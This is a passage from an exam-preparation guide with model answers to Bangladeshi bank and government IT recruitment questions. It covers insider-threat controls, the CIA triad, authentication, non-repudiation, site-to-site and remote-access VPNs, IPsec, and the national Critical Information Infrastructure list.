    - External attacks are more numerous, even if insider incidents cause more damage per event.
    - Most insider incidents are accidental, which changes the response from punishment to training/control design.
    - Third-party/vendor access is a comparable, often-omitted risk.
    - Blaming employees can mask a real CONTROL DESIGN failure — if one person can move a large sum unchecked, that's a process failure.

    (c) Controls that follow
    - Least privilege with regular access review and immediate revocation on departure.
    - Segregation of duties / maker-checker approval for financial transactions.
    - Privileged Access Management with session recording.
    - DLP and monitoring of unusual data movement; UEBA for behavioural deviations.
    - Mandatory leave / job rotation — long-running fraud usually surfaces when the person is away.
    - Security awareness training with simulated phishing (addresses the negligence majority).

    - Conclusion: agree the employee is the single greatest risk vector, but the fix is better control design and training, not distrust of staff.

## Security Principles (CIA Triad) (9)

1. **What does CIA stand for in information security? Explain each component briefly.** *[Combined Bank Officer (IT) 09.05.2026 debug it (ET: N/A)]*

Answer: CIA stands for Confidentiality, Integrity and Availability — the three fundamental goals of information security, known as the CIA triad.

   Confidentiality
   - Ensures that information is accessible only to those authorised to see it.
   - Protects against unauthorised disclosure.
   - Controls: encryption, access control, authentication, least privilege, data classification.
   - Violated by: data breach, eavesdropping, shoulder surfing, stolen credentials.

   Integrity
   - Ensures that information is accurate, complete and has not been altered by anyone unauthorised.
   - Protects against unauthorised modification.
   - Controls: hashing, digital signatures, checksums, version control, access control, audit logs.
   - Violated by: unauthorised modification of records, man-in-the-middle alteration, malware corruption.

   Availability
   - Ensures that information and systems are accessible to authorised users whenever needed.
   - Protects against disruption of access.
   - Controls: redundancy, backups, failover clusters, DDoS protection, UPS and generators, disaster recovery.
   - Violated by: DDoS attack, ransomware, hardware failure, natural disaster.

   How they interact
   - The three often pull against each other. Heavy encryption and strict access control strengthen confidentiality but can reduce availability. A completely open system is highly available but has no confidentiality.
   - Security design is therefore about BALANCE, chosen according to the data's sensitivity. A hospital emergency system prioritises availability; a classified document prioritises confidentiality.

   The three goals
   ![The CIA triad of information security: confidentiality, integrity and availability, drawn as the three sides of one triangle](images/cia-triad-gfg.webp)

   ***Confidentiality** — only authorised people can read the data; enforced by encryption, access control and authentication. **Integrity** — the data cannot be changed without detection; enforced by hashing, digital signatures, checksums and version control. **Availability** — the data and service are there when needed; enforced by redundancy, backups, DDoS protection and disaster recovery. Security means all three at once: a perfectly confidential system nobody can reach has still failed. (Diagram: GeeksforGeeks, "The CIA Triad in Cryptography".)*

2. **What is authentication and authorization? What is the CIA triad in cyber security? How does it work?** *[Combined Bank Officer (IT) 03.01.2026 debug it (ET: N/A)]*

Answer:

   (a) Authentication vs Authorisation

   | Point | Authentication | Authorisation |
   |---|---|---|
   | Question answered | Who are you? | What are you allowed to do? |
   | Purpose | Verify identity | Grant or deny permissions |
   | Order | Comes first | Comes after authentication |
   | Method | Password, OTP, biometrics, certificate | Access control lists, roles, permissions |
   | Visible to user | Yes — the user actively proves identity | Usually invisible, enforced silently |
   | Example | Logging into internet banking | Being allowed to view your own account but not another customer's |

   - Related terms: identification (claiming an identity) precedes authentication; accounting/auditing (recording what was done) follows authorisation. Together they form AAA.

   (b) The CIA triad
   - Confidentiality — only authorised people can access the information.
   - Integrity — the information is accurate and unaltered.
   - Availability — the information is accessible when needed.

   (c) How it works in practice — an online banking example
   - Confidentiality is enforced by TLS encrypting the session, by the password and OTP restricting access, and by the account being visible only to its owner.
   - Integrity is enforced by the transaction being hashed and signed, so the amount cannot be altered in transit, and by audit logs recording every change.
   - Availability is enforced by redundant servers, a DR site, DDoS protection and 24/7 monitoring, so the service is reachable when the customer needs it.

   - Each control usually serves one leg of the triad primarily, and a complete security design must address all three deliberately rather than assuming one covers the others.

   Where the triad fits
   ![Confidentiality, integrity and availability shown as the three components of the CIA triad](images/cia-triad-gfg.webp)

   ***Authentication** answers "who are you?" — password, OTP, biometric, certificate. **Authorisation** answers "what are you allowed to do?" — roles and permissions, checked after authentication. The two together deliver **confidentiality** and support **integrity**; the third leg, availability, comes from redundancy and resilience. (Diagram: GeeksforGeeks, "The CIA Triad in Cryptography".)*

3. **(a) What is the CIA triad of information system? Briefly describe its each component.** *[NPCBL Sub Assistant Engineer: Cyber Security Analyst Date: 11 July 2026 (ET: N/A)]*

Answer: The CIA triad is the foundational model of information security, defining the three properties every security control ultimately serves.

   ![The CIA triad drawn as a triangle with confidentiality, integrity and availability at its three corners, each supporting the others as the foundation of information security](images/cia-triad-gfg.webp)

   *All three are needed together. Data that is perfectly secret but unavailable is useless, and data that is available but has been altered is worse than useless. (Diagram: GeeksforGeeks, "The CIA Triad in Cryptography".)*

   (a) Confidentiality
   - Prevents unauthorised disclosure of information.
   - Achieved by: encryption at rest and in transit, strong authentication, role-based access control, least privilege, data classification and labelling, physical security.
   - Threats: data breach, eavesdropping, phishing, insider disclosure, stolen device.
   - Banking example: a customer's account balance must be visible only to that customer and authorised staff.

   (b) Integrity
   - Ensures data is accurate, complete and modified only by authorised parties in authorised ways.
   - Achieved by: cryptographic hashing, digital signatures, message authentication codes, checksums, database constraints, audit trails, version control, maker-checker approval.
   - Threats: unauthorised modification, man-in-the-middle tampering, malware corruption, human error.
   - Banking example: a transfer of 5,000 taka must not become 50,000 taka in transit or in storage.

   (c) Availability
   - Ensures authorised users can access systems and data whenever required.
   - Achieved by: redundancy and clustering, load balancing, backups with tested restores, DR site, UPS and generators, DDoS protection, capacity planning, patching.
   - Threats: DDoS, ransomware, hardware failure, power outage, natural disaster.
   - Banking example: ATMs and internet banking must work at 2 a.m. on a holiday.

   - Two further principles are often added to the triad: Authenticity (the data really is from who it claims) and Non-repudiation (the sender cannot deny sending it). Together these five are sometimes called the Parkerian or extended model.

4. **Describe how the principles of Confidentiality, Integrity, and Availability work together to protect organizational data, and provide one real-world example of a security breach where one or more of these principles were compromised.** *[Combined Bank Senior Officer (IT) 17.10.2025 compact it 1428 (ET: E-Zone)]*

Answer:

   (a) How the three work together
   - All three are required simultaneously. Protecting only one leaves the data effectively unprotected.
   - Confidentiality without availability is useless — data encrypted so thoroughly that nobody can retrieve it serves no business purpose.
   - Availability without confidentiality is dangerous — a database open to everyone is always available and completely insecure.
   - Integrity underpins both — data that is available and secret but WRONG causes decisions to fail. A bank whose balances are accurate is more important than one whose balances are merely secret.

   The balance is set by context
   - A hospital emergency system weights availability highest — a doctor must reach the record instantly.
   - A classified intelligence document weights confidentiality highest — better inaccessible than disclosed.
   - A banking ledger weights integrity highest — a wrong balance is worse than a slow one.

   Layered controls serve all three at once
   - Encryption serves confidentiality; hashing and signatures serve integrity; redundancy and backups serve availability. Access control and monitoring serve all three.

   (b) Real-world example — the Bangladesh Bank heist, February 2016
   - Attackers compromised the bank's SWIFT terminal and issued 35 fraudulent transfer instructions totalling about USD 951 million, of which USD 81 million reached accounts in the Philippines.

   Which principles were compromised
   - Confidentiality — attackers obtained SWIFT operator credentials and had read access to the payment system and internal network for weeks beforehand.
   - Integrity — fraudulent payment instructions were INJECTED into the system and appeared legitimate. Malware also altered the SWIFT software's database checks so the fraudulent messages passed validation.
   - Availability — malware manipulated the printer that produced confirmation slips, so staff did not see the transactions. The attack was also timed across a weekend and holidays to delay detection.

   Contributing weaknesses
   - Flat network with no segmentation between the SWIFT terminal and the general network, weak second-hand network equipment, no multi-factor authentication on critical systems, and insufficient monitoring.

   - The lesson: the attack succeeded not by breaking cryptography but by breaching all three principles through ordinary control failures — segmentation, authentication, monitoring and logging.

   The three working together
   ![The CIA triad with confidentiality, integrity and availability as the three sides of information security](images/cia-triad-gfg.webp)

   *Take a bank's transaction record. **Confidentiality** keeps the balance visible only to the account holder and authorised staff. **Integrity** guarantees the amount is exactly what was authorised and that no one has altered it. **Availability** means the customer can reach the account at 2 a.m. on a holiday. Lose any one and the other two lose their value. (Diagram: GeeksforGeeks, "The CIA Triad in Cryptography".)*

5. **What is CIA Triad?** *[EGCB Sub-Divisional Engineer (ICT) 28.01.2023 compact it 563 (ET: BUET)], [Teletalk Assistant Manager (IT) 2023 compact it 465 (ET: N/A)]*

Answer: The CIA triad is the core model of information security, consisting of three principles that every security control exists to protect.

   | Principle | Meaning | Achieved by | Violated by |
   |---|---|---|---|
   | Confidentiality | Only authorised people can access the data | Encryption, access control, authentication, least privilege | Data breach, eavesdropping, phishing |
   | Integrity | Data is accurate and unaltered | Hashing, digital signatures, checksums, audit logs | Unauthorised modification, MITM tampering |
   | Availability | Data and systems are accessible when needed | Redundancy, backups, DR site, DDoS protection | DDoS, ransomware, hardware failure |

   Why the triad matters
   - It gives a complete framework for assessing security. Every threat can be classified by which leg it attacks, and every control by which leg it protects.
   - It forces balance. Strengthening one leg often weakens another, so the design must be deliberate rather than accidental.

   Extended model
   - Two further properties are commonly added: Authenticity (the data genuinely originates from the claimed source) and Non-repudiation (the originator cannot later deny it).

   Mapping attacks to the triad

   | Attack | Principle violated |
   |---|---|
   | Eavesdropping, data theft | Confidentiality |
   | Data tampering, MITM modification | Integrity |
   | DDoS, ransomware | Availability |

   The triad
   ![The three principles of the CIA triad — confidentiality, integrity and availability](images/cia-triad-gfg.webp)

   *The CIA triad is the three-part definition of information security: keep data **secret** from those who should not see it, keep it **accurate and unaltered**, and keep it **accessible** to those who should have it. Every control you can name serves one of the three. (Diagram: GeeksforGeeks, "The CIA Triad in Cryptography".)*

6. **Preserving confidentiality integrity and availability of data is a restatement of the concern over falsification, interception, masquerade and denial of service. Explain how the first three concepts relate to the last four.** *[Bangladesh Bank Assistant Programmer 03.02.2023 compact it 435 (ET: BIBM)]*

Answer: Each of the four threats attacks one or more of the three principles. The mapping is as follows.

   | Threat | Principle violated | Explanation |
   |---|---|---|
   | Interception | Confidentiality | An unauthorised party gains access to data in transit or at rest. Nothing is changed and nothing stops working — only secrecy is lost. This is a passive attack |
   | Falsification | Integrity | Data is created, altered or deleted without authorisation, so it is no longer accurate. An active attack |
   | Masquerade | Confidentiality AND Integrity | An attacker impersonates a legitimate entity. Posing as a valid user gives them access to data they should not see (confidentiality) and lets them issue instructions as that user (integrity). It also violates authenticity |
   | Denial of Service | Availability | Legitimate users are prevented from accessing the system. No data is read or altered — only access is destroyed |

   Detailed relationships

   Confidentiality ← Interception and Masquerade
   - Interception breaks confidentiality directly, by reading data in transit. Countermeasure: encryption.
   - Masquerade breaks it indirectly, by obtaining authorised access under a false identity. Countermeasure: strong authentication and MFA.

   Integrity ← Falsification and Masquerade
   - Falsification is the direct attack — modifying a payment amount or a database record. Countermeasure: hashing, digital signatures, audit trails.
   - Masquerade enables it, because an attacker acting as an authorised user can make changes that appear legitimate. Countermeasure: authentication plus segregation of duties and maker-checker approval.

   Availability ← Denial of Service
   - The only one of the four that attacks availability. Countermeasure: redundancy, DDoS protection, capacity planning, backups.

   Grouping by attack nature
   - Passive — interception only. Hard to detect, easy to prevent with encryption.
   - Active — falsification, masquerade and DoS. Harder to prevent, easier to detect with integrity checks and monitoring.

   - The statement in the question is therefore accurate: the three positive goals (C, I, A) and the four negative threats describe the same security problem from opposite directions — what we want to preserve, and what would destroy it.

   What the statement restates
   ![Confidentiality, integrity and availability as the three sides of the CIA triad](images/cia-triad-gfg.webp)

   *"Preserving confidentiality, integrity and availability of data" is the textbook definition of **computer security** (information security) itself — it is the CIA triad stated in words. (Diagram: GeeksforGeeks, "The CIA Triad in Cryptography".)*

7. **Information System কী? Information Syetem -এর সুরক্ষায় প্রয়োজনীয় পদক্ষেপ সংক্ষেপে বর্ণনা করুন?** *[41th BCS 2021 compact it 883-884 (ET: N/A)]*

Answer:

   (a) Information System
   - An organised combination of people, hardware, software, data, networks and procedures that collects, processes, stores and distributes information to support decision making and operations in an organisation.

   Five components
   - Hardware — servers, computers, network devices, storage.
   - Software — operating systems, databases, applications.
   - Data — the raw facts and the information produced from them.
   - People — users, operators, analysts, administrators.
   - Procedures — the documented rules for operating the system.

   Types
   - TPS (transaction processing), MIS (management reporting), DSS (decision support), ESS (executive support), ERP, CRM.

   (b) Necessary steps to secure an information system

   Technical measures
   - Access control — strong authentication, multi-factor authentication, role-based permissions, least privilege.
   - Encryption of data at rest and in transit.
   - Firewall, IPS and network segmentation to contain any breach.
   - Antivirus and EDR on every endpoint.
   - Patch management — the single most effective technical control.
   - Backup following the 3-2-1 rule, with tested restores.
   - Logging and monitoring through a SIEM.

   Physical measures
   - Controlled access to server rooms with biometrics and CCTV, UPS and generator, fire detection and clean-agent suppression, environmental monitoring.

   Administrative measures
   - Written security policy and acceptable use policy.
   - Security awareness training for all staff, with simulated phishing.
   - Incident response plan and business continuity / DR plan, both tested.
   - Segregation of duties and maker-checker approval for financial operations.
   - Regular audit and VAPT.
   - Vendor risk assessment and background verification at recruitment.

   Legal and compliance
   - Compliance with the Bangladesh Bank ICT Security Guideline, ISO 27001 and applicable data protection law.

   - Guiding principle: defence in depth — technical, physical and administrative layers together, since no single control is sufficient.

8. **What is non-repudiation in network security? Give a proper example.** *[Bangladesh Water Development Board Assistant Programmer 2018 compact it 1189 (ET: N/A)]*

Answer: Non-repudiation is the assurance that someone cannot later DENY having sent a message or performed an action. It provides undeniable proof of origin and of delivery.

   Why it is needed
   - Authentication proves who someone is at the time of the transaction. Non-repudiation proves it AFTERWARDS, to a third party such as a court or auditor, even if the person now denies it.

   How it is achieved
   - Digital signatures — the primary mechanism. The sender signs with their PRIVATE key, which only they possess. Anyone can verify it with the public key, so the sender cannot credibly claim someone else produced it.
   - Digital certificates from a trusted CA, binding that key to a verified identity.
   - Audit logs and timestamps, ideally from a trusted timestamping authority.
   - Blockchain, where records are immutable and publicly verifiable.

   Proper example — a bank payment instruction
   - A corporate customer sends an instruction to transfer 50 lakh taka, signed with their private key.
   - The bank verifies the signature with the customer's public key from their certificate and executes the transfer.
   - Later the customer claims they never authorised it and demands a refund.
   - The bank produces the signed instruction. Since only the customer holds that private key, the signature could not have been produced by anyone else. The customer cannot repudiate the transaction.
   - Without a digital signature, the bank would have only its own logs, which the customer could argue were fabricated.

   Second example — email
   - A digitally signed email proves the sender wrote it. An ordinary unsigned email proves nothing, because the From address is trivially forged.

   Where non-repudiation sits
   - It is not part of the original CIA triad; it is added in the extended model alongside authenticity. It is the property that makes electronic contracts, e-tendering and digital banking legally workable, and it is why the ICT Act 2006 gives digital signatures legal recognition in Bangladesh.

9. **Person A gives Person B access to an account. Person B discovers a weakness and subsequently sends an unauthorized or malicious request that appears to originate from Person A. Answer the following:** *[BPDB Assistant Engineer (CSE) 09.10.2026 (ET: N/A)]*
(i) Which property of the CIA triad is violated when an unauthorized person modifies data? (ii) What is the attack called when someone pretends to be another user? (iii) What security mechanism should be used to verify the identity of the person making a request? (iv) What security problem arises when multiple people share the same user account? (v) What measures should an organization implement to prevent this problem and maintain accountability?

   Answer (i): Integrity. Integrity means data may be changed only by an authorized person in an authorized way, so an unauthorized modification breaks it. (Confidentiality = no unauthorized reading, Availability = the service stays usable.)

   Answer (ii): Impersonation, also called a spoofing or masquerade attack. Here the request only looks as if it came from Person A, so it is identity spoofing; when a victim session is abused to send such a request it is called request forgery (CSRF).

   Answer (iii): Authentication - proving that the requester really is who they claim to be.
   - Multi-factor authentication: password (something you know) + OTP or hardware token (something you have) + biometric (something you are).
   - Digital signature or certificate on the request, which also gives non-repudiation.
   - After authentication, authorization (access control) decides what that identity is allowed to do.

   Answer (iv): A shared account destroys accountability. Every action appears under one user ID, so the audit log cannot say who actually did it, non-repudiation is lost, forensic investigation after an incident fails, and access cannot be revoked for one person without disturbing all the others.

   Answer (v): Measures that restore accountability
   - Give every person a unique user ID and forbid credential sharing in the security policy.
   - Enforce multi-factor authentication and a strong password policy with periodic change.
   - Apply role-based access control with least privilege, so an ID holds only the rights its job needs.
   - Keep tamper-proof audit logs (who, what, when, from where) and review them regularly.
   - Use privileged access management for admin accounts: check-out, time limit and session recording.
   - Revoke access on transfer or exit, and run periodic access reviews.

## VPN & Tunneling Protocols (IPsec, SSL VPN) (7)

1. **What is the purpose of VPN used in computer security?** *[Dhaka Mass Transit Company Limited (DMTCL) Assistant Engineer (ICT) 27.01.2023 compact it 476 (ET: N/A)]*

Answer: A VPN (Virtual Private Network) creates an encrypted tunnel across a public network, so that data travels as if it were on a private network.

   Purposes in computer security
   - Confidentiality — all traffic inside the tunnel is encrypted, so an attacker on public Wi-Fi or an ISP cannot read it.
   - Secure remote access — employees working from home reach internal servers safely, without exposing those servers to the internet.
   - Connecting branch offices — a site-to-site VPN links two offices over the internet at a fraction of the cost of a leased line.
   - Authentication — only users with valid credentials or certificates can establish the tunnel.
   - Integrity — the protocol detects any modification of the data in transit.
   - Hiding the internal network — internal IP addresses and topology are not exposed.
   - Anonymity and location masking — the destination sees the VPN server's IP, not the user's.
   - Bypassing geographic restrictions and censorship.
   - Protection on untrusted networks — hotel, airport and café Wi-Fi become usable for sensitive work.

   Common protocols
   - IPsec (network layer), SSL/TLS VPN (browser based), OpenVPN, WireGuard, L2TP/IPsec. PPTP is obsolete and insecure.

   - Limitation worth noting: a VPN protects the CHANNEL, not the endpoints. An infected laptop connected by VPN brings its malware straight onto the corporate network, which is why endpoint health checking is used alongside.

2. **In which layer IPsec works?** *[BCC Assistant Programmer 11.11.2023 compact it 547 (ET: N/A)]*

Answer: IPsec works at the Network layer (Layer 3) of the OSI model, and at the Internet layer of the TCP/IP model.

   Why the layer matters
   - Operating at layer 3 means IPsec protects every application automatically, without any change to the applications themselves. HTTP, FTP, SMTP and any other protocol carried over IP are all secured.
   - By contrast, SSL/TLS works at the Transport/Session layer (Layer 4-5) and secures only the applications written to use it.

   IPsec components
   - AH (Authentication Header) — provides authentication and integrity, but NOT encryption.
   - ESP (Encapsulating Security Payload) — provides encryption, authentication and integrity. This is what is normally used.
   - IKE (Internet Key Exchange) — negotiates the security association and exchanges keys, on UDP port 500.

   Two modes

   | Mode | What is protected | Used for |
   |---|---|---|
   | Transport mode | Only the payload; the original IP header is kept | Host-to-host communication |
   | Tunnel mode | The ENTIRE original packet is encrypted and given a new IP header | Site-to-site VPN — the standard choice |

   - Tunnel mode is what makes a site-to-site VPN possible, because the original source and destination addresses are hidden inside the encrypted payload.

   Where IPsec operates
   ![The IPsec architecture showing AH, ESP, security associations and the IKE key exchange protocol](images/ipsec-architecture-gfg.webp)

   *IPsec works at the **network layer (Layer 3)** of the OSI model — it protects IP packets themselves, so every protocol above it is secured without any change to the applications. That is the key difference from SSL/TLS, which sits at the transport/session boundary and must be built into each application. (Diagram: GeeksforGeeks, "IP Security (IPSec)".)*

3. **What is VPN? How it is working.** *[BOF Assistant Programmer 2022 compact it 732 (ET: MIST)]*

Answer: A VPN is a technology that creates a secure encrypted tunnel over a public network, allowing private data to travel across the internet as if it were on a private link.

   How it works
   ![A VPN tunnel: the user's device runs a VPN client which authenticates to a VPN gateway and builds an encrypted tunnel across the public internet, so that traffic reaches the private network as if the device were physically inside it](images/vpn-tunnel.webp)

   *Everything inside the tunnel is encrypted before it leaves the device, so an eavesdropper on the public network — a café Wi-Fi, an ISP — sees only ciphertext between the device and the gateway. (Diagram: GeeksforGeeks, "Virtual Private Network (VPN)".)*

   - Step 1 — Authentication. The client contacts the VPN server and proves its identity with a username and password, a certificate, or a pre-shared key.
   - Step 2 — Tunnel establishment. Both sides negotiate the encryption algorithm and exchange keys, typically using IKE for IPsec or a TLS handshake for SSL VPN.
   - Step 3 — Encapsulation. Each original packet is wrapped inside a new packet — the original headers and payload become the payload of the outer packet.
   - Step 4 — Encryption. The encapsulated packet is encrypted, so anyone intercepting it sees only ciphertext with the VPN server as the visible destination.
   - Step 5 — Transmission. The packet crosses the public internet normally.
   - Step 6 — Decryption and forwarding. The VPN server decrypts, removes the outer wrapper and forwards the original packet to its real destination.
   - The return path reverses the process.

   Protocols
   - IPsec (layer 3), SSL/TLS VPN (browser based, no client needed), OpenVPN, WireGuard (modern, fast, simple), L2TP/IPsec. PPTP is obsolete and must not be used.

   Benefits
   - Encryption on untrusted networks, secure remote access, low-cost branch connectivity, hidden internal topology, and IP address masking.

4. **(a) How can VPN provide secure communication platform? Explain site-to-site VPN and remote-access VPN using necessary figures.** *[BPSC Sub-Assistant Engineer (Ministry of Agriculture) 2021 compact it 800 (ET: N/A)]*

Answer:

   (a) How a VPN provides secure communication
   - Encryption — AES or ChaCha20 encrypts everything inside the tunnel, so interception yields only ciphertext.
   - Authentication — certificates, pre-shared keys or user credentials ensure only authorised endpoints can join.
   - Integrity — HMAC detects any tampering with packets in transit.
   - Tunnelling / encapsulation — the original packet including its addresses is hidden inside the outer packet, concealing the internal topology.
   - Key exchange — IKE or TLS establishes fresh session keys, ideally with forward secrecy.

   (b) Site-to-Site VPN
   - Connects two entire NETWORKS — typically a head office and a branch — through VPN gateways at each end. Individual computers need no VPN software; the gateways handle everything.

   ```
   SITE-TO-SITE VPN  -  joins two whole networks

   +------------------------+                         +------------------------+
   |   HEAD OFFICE LAN      |                         |   BRANCH OFFICE LAN    |
   |   192.168.1.0/24       |                         |   192.168.2.0/24       |
   |   PC    Server         |                         |   PC    Printer        |
   +-----------+------------+                         +------------+-----------+
               |                                                   |
      +-----------------+        encrypted IPsec tunnel     +-----------------+
      | VPN Gateway 1   |========== over the public ========| VPN Gateway 2   |
      | (router/firewall|           internet                | (router/firewall|
      +-----------------+                                   +-----------------+

   - The TUNNEL is between the two GATEWAYS, not between the individual PCs.
   - No software is installed on any PC; the users do not even know it exists.
   - The two LANs behave as one private network.
   - Normally built with IPsec in tunnel mode. Always on, permanent.
   ```

   - Uses IPsec in tunnel mode, and the tunnel is permanently established.
   - Transparent to users — a branch employee reaches head office servers exactly as if on the same LAN.
   - Two forms: intranet VPN (offices of the same organisation) and extranet VPN (connecting to a partner or supplier).

   (c) Remote-Access VPN
   - Connects an INDIVIDUAL USER to the corporate network from anywhere. VPN client software runs on the user's own device.

   ```
   REMOTE-ACCESS VPN  -  joins one DEVICE to a network

   Employee laptop (home)  ----\
                                \     encrypted tunnel
   Employee phone (travelling) --+---- over the public ----> +------------------+
                                /      internet              | VPN Gateway /    |
   Employee laptop (cafe)  ----/                             | Concentrator     |
                                                             +------------------+
                                                                      |
                                                             +------------------+
                                                             |  Corporate LAN   |
                                                             | servers, files,  |
                                                             | intranet, ERP    |
                                                             +------------------+

   - VPN CLIENT SOFTWARE runs on each device; the user logs in, usually with
     a password plus an OTP or a certificate.
   - Built with SSL/TLS VPN (browser-friendly) or IPsec with IKEv2.
   - Connected on demand, not permanently.
   - Each device gets an IP address from the corporate range while connected.
   ```

   - Uses SSL/TLS VPN (often browser-based, no client install) or IPsec with a client.
   - Established on demand, and torn down when the user disconnects.
   - Requires per-user authentication, ideally with MFA.

   Comparison

   | Point | Site-to-Site | Remote-Access |
   |---|---|---|
   | Connects | Network to network | User to network |
   | Client software | Not needed on user devices | Required on each device |
   | Tunnel duration | Always on | On demand |
   | Typical protocol | IPsec tunnel mode | SSL/TLS VPN or IPsec client |
   | Scale | A few fixed sites | Many mobile users |
   | Configured by | Network administrators, once | Each user, per session |

   How the security is provided
   ![An encrypted VPN tunnel across the public internet linking two private endpoints](images/vpn-tunnel.webp)

   *The tunnel provides **encryption** (the payload is unreadable in transit), **authentication** (both ends prove who they are before the tunnel comes up), **integrity** (any alteration is detected), and **encapsulation** (the private addresses are hidden inside public packets). (Diagram: GeeksforGeeks, "Virtual Private Network (VPN)".)*

   ![The IPsec architecture with its components: Authentication Header, Encapsulating Security Payload, Security Associations and the Internet Key Exchange protocol](images/ipsec-architecture-gfg.webp)

   *At the protocol level this is usually **IPsec**: **AH** for authentication and integrity, **ESP** for encryption, **IKE** to negotiate the keys, and a **Security Association** holding the agreed parameters. (Diagram: GeeksforGeeks, "IP Security (IPSec)".)*

5. **What is VPN? Difference between site to site VPN and Remote access VPN.** *[RAKUB Network System Engineer (PO) 10.10.2021 compact it 840 (ET: N/A)]*

Answer:

   (a) VPN
   - A Virtual Private Network creates an encrypted tunnel across a public network, so private data travels securely as if on a dedicated private link. It provides confidentiality, authentication and integrity.

   (b) Site-to-Site VPN vs Remote-Access VPN

   | Point | Site-to-Site VPN | Remote-Access VPN |
   |---|---|---|
   | What it connects | Two complete networks | One user device to a network |
   | Endpoints | VPN gateway to VPN gateway | VPN client to VPN gateway |
   | Client software on user devices | Not required | Required (or a browser for SSL VPN) |
   | Tunnel | Permanently established | Created on demand, per session |
   | User awareness | Transparent — users do not know it exists | The user actively connects |
   | Typical protocol | IPsec in tunnel mode | SSL/TLS VPN, or IPsec with a client |
   | Authentication | Between gateways, using certificates or a pre-shared key | Per user, ideally with MFA |
   | Number of connections | Few and fixed | Many and variable |
   | Bandwidth need | High — carries all inter-office traffic | Moderate per user |
   | Typical use | Head office to branch office | Employee working from home or travelling |
   | Management | Configured once by network admins | Managed per user account |

   When each is used
   - Site-to-site — a bank connecting 50 branches to head office. Cheaper than leased lines and requires no configuration on individual PCs.
   - Remote-access — the same bank's officers connecting from home, or an auditor accessing systems while travelling.

   - Most organisations run both: site-to-site tunnels for permanent branch connectivity, and a remote-access concentrator for mobile staff.

   The tunnel, drawn
   ![A VPN tunnel carrying encrypted traffic across the public internet between two endpoints, so that the data is unreadable to anyone on the path](images/vpn-tunnel.webp)

   *A **VPN** builds an encrypted tunnel over the public internet, so a remote user or a branch office behaves as if it were on the private network. **Site-to-site** VPN joins two whole networks — a gateway at each end, permanently up, invisible to the individual hosts; it is how a head office connects to its branches. **Remote-access** VPN connects one user's device to the office network, set up on demand by client software and authenticated per user; it is how a staff member works from home. (Diagram: GeeksforGeeks, "Virtual Private Network (VPN)".)*

6. **What is VPN? Why we use it?** *[Sonali Bank Ltd. Officer IT 2021 compact it 909 (ET: N/A)]*

Answer:

   (a) VPN
   - A Virtual Private Network is a technology that establishes an encrypted tunnel over a public network such as the internet, so that data travels privately and securely between two points.

   (b) Why we use it

   Security reasons
   - Encryption of traffic — protects data from eavesdropping on public Wi-Fi, hotel networks and untrusted ISPs.
   - Secure remote access — staff reach internal systems without those systems being exposed to the internet.
   - Authentication — only verified users and devices can establish the tunnel.
   - Data integrity — tampering in transit is detected.
   - Hides internal network structure from outside observers.

   Business reasons
   - Cost saving — a site-to-site VPN over the internet costs far less than a dedicated leased line between offices.
   - Supports remote and hybrid work — a necessity since 2020.
   - Connects branches, ATMs and partner organisations securely.
   - Compliance — regulators including Bangladesh Bank require encrypted remote access to banking systems.

   Practical reasons
   - Privacy — the ISP and websites see the VPN server's address, not the user's.
   - Bypassing geographic restrictions and censorship.
   - Safe use of public networks for banking and email.

   - Limitation to state: a VPN secures the connection, not the device. An infected laptop on a VPN carries its malware directly into the corporate network, so endpoint security and posture checking must accompany it.

   কেন VPN ব্যবহার করা হয়
   ![A VPN tunnel protecting traffic as it crosses the public internet](images/vpn-tunnel.webp)

   *কারণগুলো — পাবলিক নেটওয়ার্কে (বিশেষত খোলা Wi-Fi-তে) ট্রাফিক এনক্রিপ্ট করে গোপনীয়তা রক্ষা, দূর থেকে অফিসের অভ্যন্তরীণ সার্ভারে নিরাপদে প্রবেশ, শাখা অফিসগুলোকে এক নেটওয়ার্কে যুক্ত করা, প্রকৃত IP ঠিকানা আড়াল করা, এবং ভাড়া করা লিজড লাইনের তুলনায় অনেক কম খরচে ব্যক্তিগত সংযোগ পাওয়া। (Diagram: GeeksforGeeks, "Virtual Private Network (VPN)".)*

7. **Define Virtual Private Network (VPN). Explain how VPN works and distinguish between Site-to-Site VPN and Remote Access VPN with suitable examples in a banking network.** *[Combined Bank Assistant Engineer (IT) 28.11.2026 (ET: CTI)]*

   Answer: A `Virtual Private Network (VPN)` is a technology that creates a secure, encrypted connection ("tunnel") over a public network like the internet. It lets remote users or branch offices safely connect to a private corporate network as if they were physically inside the building.

   ![Diagram showing a VPN creating an encrypted tunnel through the public internet between a user and a private network](images/vpn-tunnel.webp)

   *A VPN builds an encrypted tunnel across the public internet. (Diagram: GeeksforGeeks, "Virtual Private Network".)*

   How a VPN Works
   - **Authentication:** The user or branch router proves its identity using certificates, passwords, or multi-factor authentication (MFA).
   - **Encryption & Tunneling:** Before data leaves the device, the VPN wraps and encrypts each packet inside another packet (`tunneling`) using protocols like `IPsec` or `SSL/TLS`. Even if hackers intercept the traffic on the internet, they only see unreadable scrambled data.
   - **Decryption:** When the packet reaches the bank's VPN gateway, the gateway unwraps and decrypts it and forwards it to the internal server.

   Site-to-Site VPN vs Remote Access VPN

   | Feature | Site-to-Site VPN | Remote Access VPN |
   |---|---|---|
   | What it connects | Entire office network to another network | One individual device to the office network |
   | Endpoint | Routers or firewalls at each office | VPN client app on a laptop/phone to VPN gateway |
   | User Setup | Transparent; staff need no VPN app | User logs in manually with VPN software |
   | Main Protocol | Usually `IPsec` | `SSL/TLS` or `IPsec` |
   | Banking Example | Connecting a rural branch LAN to Head Office Data Center 24/7 | An IT engineer working from home connecting securely to fix a core server |

## Critical Information Infrastructure (CII) & Cyber Governance (3)

1. **What is CII? How many CII organizations? Name 10 CII organization name.** *[BEPRC Assistant Programmer 08.08.2026 (ET: N/A)]*


Answer:

   (a) What CII is
   - **Critical Information Infrastructure (CII)** means the computer systems, networks and data whose **destruction or disruption would have a debilitating effect on national security, the economy, public health or public safety**.
   - The idea is that some IT systems are not merely important to their owner — if they stop, the country stops. A bank's ledger, the national ID database, the power-grid control system and the passport system are in that class.
   - In Bangladesh a CII is **declared by government gazette**, issued by the ICT Division, and once declared the organisation carries stricter legal obligations for security, audit and incident reporting.
   - Sectors typically covered: government administration, banking and finance, energy and power, telecommunications, health, transport, water and defence.

   (b) How many CII organisations in Bangladesh
   - The **first gazette, on 21 September 2022**, declared **29 organisations** under section 15 of the Digital Security Act 2018.
   - The list has been **extended by later gazettes**. Reports through 2023–2026 give the running total as 34, then 36; the gazette of **31 August 2026**, issued under the 2026 cyber law, added **Chattogram Port Authority**, which press reports place at **37**.
